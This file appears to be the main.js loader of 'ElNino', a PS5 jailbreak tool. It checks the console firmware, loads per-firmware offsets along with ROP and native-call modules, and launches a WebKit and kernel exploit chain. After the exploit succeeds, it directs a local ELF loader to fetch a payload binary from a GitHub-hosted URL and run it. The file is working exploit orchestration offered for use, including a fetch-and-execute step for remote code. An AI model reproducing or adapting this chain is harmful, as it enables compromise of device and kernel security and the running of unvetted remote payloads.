//#region Errors
window.onerror = function (message, source, line, column, error) {
  let msg = message;

  if (error && error.stack) {
    msg += `\n${error.stack}`;
  } else {
    msg += `\n@${source}:${line}:${column}`;
  }

  logger.error(msg);
  set_progress(100, 'An error occurred. See the log above.', 'error');
  return true;
};

window.onunhandledrejection = function (event) {
  const err = event.reason;

  let msg = err && err.message ? err.message : String(err);

  if (err && err.stack) {
    msg += `\n${err.stack}`;
  }

  logger.error(msg);
  set_progress(100, 'An error occurred. See the log above.', 'error');
};
//#endregion

//#region Loader
const LOAD_TIMEOUT_MS = 15000;
const CACHE_TAG = String(Date.now());

// Base URL for the rest of the src/ chain. Derived from where main.js itself
// was loaded from, so if index.html fell back to the GitHub Pages copy of
// main.js, its dependencies are pulled from the same origin rather than from
// the (possibly broken) host the page is served on.
const CHAIN_BASE = (function () {
  const self = document.currentScript && document.currentScript.src;
  const m = self && self.match(/^(.*\/)src\/main\.js(?:\?.*)?$/);
  return m ? m[1] : '';
})();

function load_script(src) {
  if (CHAIN_BASE && src.indexOf('://') === -1) {
    src = CHAIN_BASE + src;
  }
  return new Promise((resolve, reject) => {
    const script = document.createElement('script');
    const timer = setTimeout(() => {
      cleanup();
      reject(new Error(`Timeout loading script: ${src}`));
    }, LOAD_TIMEOUT_MS);

    function cleanup() {
      clearTimeout(timer);
      script.onload = null;
      script.onerror = null;
      script.remove();
    }

    script.src = src.includes('?') ? src : `${src}?v=${CACHE_TAG}`;
    script.onload = () => {
      cleanup();
      resolve();
    };
    script.onerror = () => {
      cleanup();
      reject(new Error(`Failed to load script: ${src}`));
    };

    document.head.appendChild(script);
  });
}
//#endregion

//#region UI Progress (coarse milestones only; no DOM observer during FontRanges)
let _progress = 0;

function set_progress(pct, message, state) {
  try {
    const bar = document.getElementById('progressBar');
    const label = document.getElementById('progressLabel');
    const container = document.getElementById('progressContainer');
    if (typeof pct === 'number') {
      _progress = Math.max(_progress, Math.min(100, pct));
      if (bar) bar.style.width = _progress + '%';
      if (container) container.setAttribute('aria-valuenow', String(_progress));
    }
    if (label && message) label.textContent = message;
    if (container && state) container.setAttribute('data-state', state);
  } catch (ignore) {}
}

function show_firmware(fw, supported) {
  try {
    const el = document.getElementById('hud-fw');
    if (!el) return;
    el.textContent = `FW ${fw} (${supported ? 'Supported' : 'Unsupported'})`;
    el.classList.remove('fw-ok', 'fw-bad');
    el.classList.add(supported ? 'fw-ok' : 'fw-bad');
  } catch (ignore) {}
}
//#endregion

//#region Bootstrap
async function main() {
  set_progress(5, 'Loading core runtime...', 'running');
  await load_script('src/core.js');
  logger.init();

  version.init();

  await load_script('src/firmware/supported.js');

  if (version.console !== 5) throw new Error(`Unsupported console ${version.console}`);

  const fw_supported =
    typeof SUPPORTED_FIRMWARES !== 'undefined' && SUPPORTED_FIRMWARES.indexOf(FW_VERSION) !== -1;
  show_firmware(FW_VERSION, fw_supported);

  if (!fw_supported) {
    const list =
      typeof SUPPORTED_FIRMWARES !== 'undefined' ? SUPPORTED_FIRMWARES.join(', ') : '(none)';
    logger.info(`Firmware ${FW_VERSION} is not supported by ElNino.`);
    logger.info(`Supported firmwares: ${list}.`);
    set_progress(100, `Unsupported firmware ${FW_VERSION}`, 'error');
    return;
  }

  logger.info(`Detected PS5 firmware ${FW_VERSION} — supported.`);
  set_progress(15, `Loading offsets & modules for PS5 ${FW_VERSION}...`, 'running');

  await load_script(`src/firmware/offsets/${FW_VERSION}.js`);
  if (typeof OFFSETS === 'undefined' || OFFSETS.firmware !== FW_VERSION) {
    throw new Error(`Offsets do not match firmware ${FW_VERSION}`);
  }
  if (OFFSETS.calibrated === false) {
    logger.info(`offsets: placeholder values for ${FW_VERSION}`);
  }
  await load_script(`src/firmware/calibration/${FW_VERSION}.js`);
  if (typeof GEOMETRY === 'undefined' || GEOMETRY.firmware !== FW_VERSION) {
    throw new Error(`Calibration does not match firmware ${FW_VERSION}`);
  }
  if (!GEOMETRY.calibrated) {
    logger.info(`geometry: placeholder values for ${FW_VERSION}`);
  }
  await load_script('src/firmware/impl.js');
  await load_script('src/webkit/arw.js');
  const bootScript = /(?:\?|&)(?:full|debug|slow)=1\b/.test(window.location.search)
    ? 'src/native/boot.original.js'
    : 'src/native/boot.fast.js';
  await load_script(bootScript);
  await load_script('src/native/rop.js');
  await load_script('src/native/call.js');
  await load_script('src/native/arena.js');
  await load_script('src/userland.js');
  await load_script('src/webkit/fontranges-entry.js');

  set_progress(30, 'Running ElNino WebKit & kernel exploit...', 'running');
  const result = await fontranges_main();

  if (!result.ok) {
    logger.error(`verdict: ${result.verdict}`);
    set_progress(100, 'Exploit failed — restart PS5 and retry.', 'error');
    return;
  }

  logger.info(`pid = ${result.verdict}`);
  set_progress(90, 'ELF loader ready — starting Payload Manager...', 'running');

  // Chain is done and elfldr is up on 127.0.0.1:9021. Auto-load the Payload
  // Manager via TOP-LEVEL NAVIGATION to elfldr's ?uri endpoint.
  try {
    const pmUrl = 'https://raw.githubusercontent.com/Edigax/ps5-14xx-host/main/payloads/pldmgr_v0.6.6.elf';
    const dest = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(pmUrl);
    logger.info('');
    logger.info('=== Jailbreak complete — loading PS5 Payload Manager v0.6.6 now... ===');
    logger.info(`via elfldr: ${dest}`);
    setTimeout(() => {
      set_progress(100, 'Payload Manager launched.', 'done');
      try { window.location.href = dest; } catch (e) {}
    }, 3000);
  } catch (e) {
    logger.error(`pldmgr autoload: ${(e && e.message) || e}`);
    set_progress(100, 'Failed to launch Payload Manager.', 'error');
  }
}
//#endregion

main().catch((error) => {
  logger.error((error && error.stack) || error);
  set_progress(100, 'An error occurred. See the log above.', 'error');
});
